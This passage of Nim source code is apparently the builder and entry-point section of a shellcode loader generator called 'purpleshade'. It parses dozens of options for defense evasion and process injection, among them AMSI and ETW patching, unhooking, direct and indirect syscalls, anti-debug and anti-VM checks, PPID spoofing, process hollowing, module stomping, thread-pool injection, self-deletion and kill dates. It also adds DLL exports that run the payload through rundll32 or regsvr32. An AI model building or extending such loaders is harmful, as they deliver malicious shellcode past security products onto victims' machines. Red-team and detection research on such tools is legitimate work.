    if exitCode != 0:
      echo "[!] Compilation failed:"
      echo output
      removeFile(tempSource)
      quit(1)

    # Clean up
    removeFile(tempSource)

    echo ""
    echo &"[+] Payload created: {config.outputFile}"
    echo &"[+] Watermark: {watermark}"
    echo ""
    echo "Features enabled:"
    echo &"  Direct syscalls: {config.directSyscalls}"
    echo &"  Indirect syscalls: {config.indirectSyscalls}"
    echo &"  HWBP syscalls: {config.hwbpSyscalls}"
    echo &"  Pool Party TP_WAIT: {config.poolPartyWait}"
    echo &"  Worker Factory: {config.workerFactory}"
    echo &"  TP_TIMER: {config.tpTimer}"
    echo &"  Early Cascade: {config.earlyCascade}"
    echo &"  Transacted Hollowing: {config.transactedHollowing}"
    echo &"  Thread Name-Calling: {config.threadNameCalling}"
    echo &"  Early Bird APC: {config.earlyBird}"
    echo &"  Exit via RtlExitUserThread: {config.exitRtl}"
    echo &"  Caro-Kann evasion: {config.caroKann}"
    if config.caroKann:
      echo &"    Sleep time: {config.caroSleep}ms"
    echo &"  Enum child windows: {config.enumChildWindows}"
    echo &"  Enum UI languages: {config.enumUILanguages}"
    echo &"  Timer callback: {config.timerCallback}"
    echo &"  Wipe headers: {config.wipeHeaders}"
    echo &"  Self-delete: {config.selfDelete}"
    echo &"  RWX hunting: {config.rwxHunt}"
    if config.rwxHunt:
      echo &"    Target process: {rwxTargetProcess}"
    if config.ppidParent != "": echo &"  PPID spoof: {config.ppidParent}"
    if config.blockNonMs: echo "  Block non-MS DLLs: true"
    echo &"  CoE wrapper: {config.coeWrapper}"
    echo &"  Debug mode: {config.debug}"
    echo &"  AMSI patching: {config.amsiPatch}"
    echo &"  ETW patching: {config.etwPatch}"
    echo &"  ETW full patch: {config.etwFullPatch}"
    echo &"  ETW TI disable: {config.etwTiDisable}"
    echo &"  Trace blind: {config.traceBlind}"
    echo &"  API hammering: {config.apiHammer}"
    echo &"  Unhooking: {config.unhook}"
    echo &"  Anti-debug: {config.antiDebug}"
    echo &"  Anti-VM: {config.antiVM}"
    if config.domain != "" or config.username != "" or config.hostname != "":
      echo "  Guardrails: enabled"
      if config.domain != "": echo &"    Domain: {config.domain}"
      if config.username != "": echo &"    Username: {config.username}"
      if config.hostname != "": echo &"    Hostname: {config.hostname}"
    if config.killDate != "": echo &"  Kill date: {config.killDate}"

#═══════════════════════════════════════════════════════════════


# DLL ENTRY POINTS
#═══════════════════════════════════════════════════════════════

when defined(LOADER) and defined(DLL_OUTPUT):
  # Get the custom export name from compile-time define
  const dllExportName {.strdefine: "EXPORT_NAME".} = "Run"

  # Main exported function for rundll32.exe invocation
  # rundll32.exe expects: void CALLBACK EntryPoint(HWND hwnd, HINSTANCE hinst, LPSTR lpszCmdLine, int nCmdShow)
  proc dllMainExport(hwnd: HWND, hinst: HINSTANCE, lpszCmdLine: LPSTR, nCmdShow: int32) {.stdcall, exportc: dllExportName, dynlib.} =
    when defined(VERBOSE):
      echo &"[*] {dllExportName}() export called"
    executePayload()

  # Additional common export names for different invocation methods
  proc DllRegisterServer() {.stdcall, exportc, dynlib.} =
    when defined(VERBOSE):
      echo "[*] DllRegisterServer() called"
    executePayload()

  proc DllUnregisterServer() {.stdcall, exportc, dynlib.} =
    when defined(VERBOSE):
      echo "[*] DllUnregisterServer() called"
    executePayload()

  # Export with common COM name
  proc DllGetClassObject() {.stdcall, exportc, dynlib.} =
    when defined(VERBOSE):
      echo "[*] DllGetClassObject() called"
    executePayload()



#═══════════════════════════════════════════════════════════════
# MAIN ENTRY POINT
#═══════════════════════════════════════════════════════════════

proc main() =
  when defined(LOADER):
    # Loader mode - execute payload
    executePayload()
  else:
    # Builder mode - parse CLI and build payload
    let args = commandLineParams()

    if args.len == 0 or args[0] == "help" or args[0] == "--help" or args[0] == "-h":
      printHelp()
      quit(0)

    if args[0] != "build":
      echo "[!] Unknown command. Use 'purpleshade help' for usage."
      quit(1)

    var config = BuildConfig(
      domain: "",
      username: "",
      hostname: "",
      killDate: "",
      delay: 0,                 # Default: no delay (opt-in with --delay)
      exportName: "Run",
      outputFormat: FormatEXE,  # Default to EXE
      caroKann: false,          # Default: Caro-Kann disabled
      caroSleep: 10000          # Default: 10 second sleep for Caro-Kann
    )

    var i = 1
    while i < args.len:
      case args[i]:
      of "-i", "--input":
        inc i
        config.inputFile = args[i]
      of "-o", "--output":
        inc i
        config.outputFile = args[i]
      of "--dll":
        config.outputFormat = FormatDLL
      of "--export-name":
        inc i
        config.exportName = args[i]
      of "--domain":
        inc i
        config.domain = args[i]
      of "--username":
        inc i
        config.username = args[i]
      of "--hostname":
        inc i
        config.hostname = args[i]
      of "--kill-date":
        inc i
        config.killDate = args[i]
      of "--delay":
        inc i
        config.delay = parseInt(args[i])
      of "--watermark":
        inc i
        config.watermark = args[i]
      of "--amsi-patch":
        config.amsiPatch = true
      of "--etw-patch":
        config.etwPatch = true
      of "--etw-full-patch":
        config.etwFullPatch = true
      of "--etw-ti-disable":
        config.etwTiDisable = true
      of "--trace-blind":
        config.traceBlind = true
      of "--unhook":
        config.unhook = true
      of "--api-hammer":
        config.apiHammer = true
      of "--anti-debug":
        config.antiDebug = true
      of "--anti-vm":
        config.antiVM = true
      of "--direct-syscalls":
        config.directSyscalls = true
      of "--indirect-syscalls":
        config.indirectSyscalls = true
      of "--exception-dispatcher":
        config.exceptionDispatcher = true
      of "--stack-spoof":
        config.stackSpoof = true
      of "--hwbp-syscalls":
        config.hwbpSyscalls = true
      of "--stack-profile":
        inc i
        config.stackProfile = args[i]
      of "--debug":
        config.debug = true
      of "--caro-kann":
        config.caroKann = true
      of "--caro-inline":
        config.caroInline = true
      of "--caro-sleep":
        inc i
        config.caroSleep = parseInt(args[i])
      of "--spawn-process":
        inc i
        config.spawnProcess = args[i]
      of "--inject-process":
        inc i
        config.injectProcess = args[i]
      of "--ppid-spoof":
        if i + 1 < args.len and not args[i+1].startsWith("--"):
          inc i
          config.ppidParent = args[i]
        else:
          config.ppidParent = "explorer.exe"  # default
      of "--block-non-ms-dlls":
        config.blockNonMs = true
      of "--rwx-hunt":
        config.rwxHunt = true
      of "--coe-wrapper":
        config.coeWrapper = true
      # --rwx-target removed - use --inject-process instead
      of "--aes-encrypt":
        config.aesEncrypt = true
      of "--rc4-encrypt":
        config.rc4Encrypt = true
      of "--xor-encrypt":
        config.xorEncrypt = true
      of "--word-encoding":
        config.wordEncoding = true
      of "--string-encrypt":
        config.stringEncrypt = true
      of "--fibers":
        config.fibers = true
      of "--fibers-manual":
        config.fibersManual = true
      of "--threadless":
        config.threadless = true
      of "--enum-monitors":
        config.enumMonitors = true
      of "--enum-fonts":
        config.enumFonts = true
      of "--enum-locales":
        config.enumLocales = true
      of "--enum-child-windows":
        config.enumChildWindows = true
      of "--enum-ui-languages":
        config.enumUILanguages = true
      of "--timer-callback":
        config.timerCallback = true
      of "--wipe-headers":
        config.wipeHeaders = true
      of "--self-delete":
        config.selfDelete = true
      of "--callback-chain":
        config.callbackChain = true
      of "--callback-chain-delay":
        if i + 1 < args.len:
          inc i
          try:
            config.callbackChainDelay = parseInt(args[i])
            if config.callbackChainDelay < 0:
              echo "[!] Error: Callback chain delay must be >= 0"
              quit(1)
          except ValueError:
            echo "[!] Error: Invalid callback chain delay value"
            quit(1)
        else:
          echo "[!] Error: --callback-chain-delay requires a value"
          quit(1)
      of "--tail-call-chain":
        config.tailCallChain = true
      of "--thread-hijack":
        config.threadHijack = true
      of "--process-hollowing":
        config.processHollowing = true
        # Check if next argument is a path (not another flag)
        if i + 1 < args.len and not args[i + 1].startsWith("--"):
          inc i
          config.hollowTarget = args[i]
        # else: Leave empty - will use spawn process path or default to svchost.exe in builder
      of "--module-stomping":
        config.moduleStomp = true
        # Check if next argument is a DLL name (not another flag)
        if i + 1 < args.len and not args[i + 1].startsWith("--"):
          inc i
          config.moduleStompDll = args[i]
        # else: Leave empty - will default to combase.dll in builder
      of "--pool-party-wait":
        config.poolPartyWait = true
      of "--worker-factory", "--wf":
        config.workerFactory = true
      of "--tp-timer", "--timer":
        config.tpTimer = true
      of "--early-cascade":
        config.earlyCascade = true
      of "--transacted-hollowing":
        config.transactedHollowing = true
        if i + 1 < args.len and not args[i + 1].startsWith("--"):
          inc i
          config.transactedTarget = args[i]
      of "--thread-name-inject":
        config.threadNameCalling = true
      of "--early-bird":
        config.earlyBird = true
      of "--exit-rtl":
        config.exitRtl = true
      of "--iat-hashing":
        config.iatHashing = true
      else:
        echo &"[!] Unknown option: {args[i]}"
        quit(1)
      inc i

    if config.inputFile == "" or config.outputFile == "":
      echo "[!] Input and output files are required"
      printHelp()
      quit(1)

    # Validate mutually exclusive shellcode encryption modes
    var encryptionCount = 0
    if config.aesEncrypt: inc encryptionCount
    if config.rc4Encrypt: inc encryptionCount
    if config.xorEncrypt: inc encryptionCount
    if config.wordEncoding: inc encryptionCount
    if encryptionCount > 1:
      echo "[!] Error: Only one shellcode encryption mode can be used at a time"
      echo "    Choose one: --aes-encrypt, --rc4-encrypt, --xor-encrypt, or --word-encoding"
      quit(1)

    # Validate Module Stomping requires syscalls
    if config.moduleStomp:
      if not config.directSyscalls and not config.indirectSyscalls and not config.hwbpSyscalls:
        echo "[!] Error: Module Stomping requires syscalls"
        echo "    Use --direct-syscalls, --indirect-syscalls, or --hwbp-syscalls with --module-stomping"
        echo "    WinAPI does not support SEC_IMAGE mapping for DLLs"
        quit(1)

    buildPayload(config)

# Only call main() for EXE builds, not DLL builds (DLLs use DllMain)
when isMainModule:
  when not defined(DLL_OUTPUT):
    main()


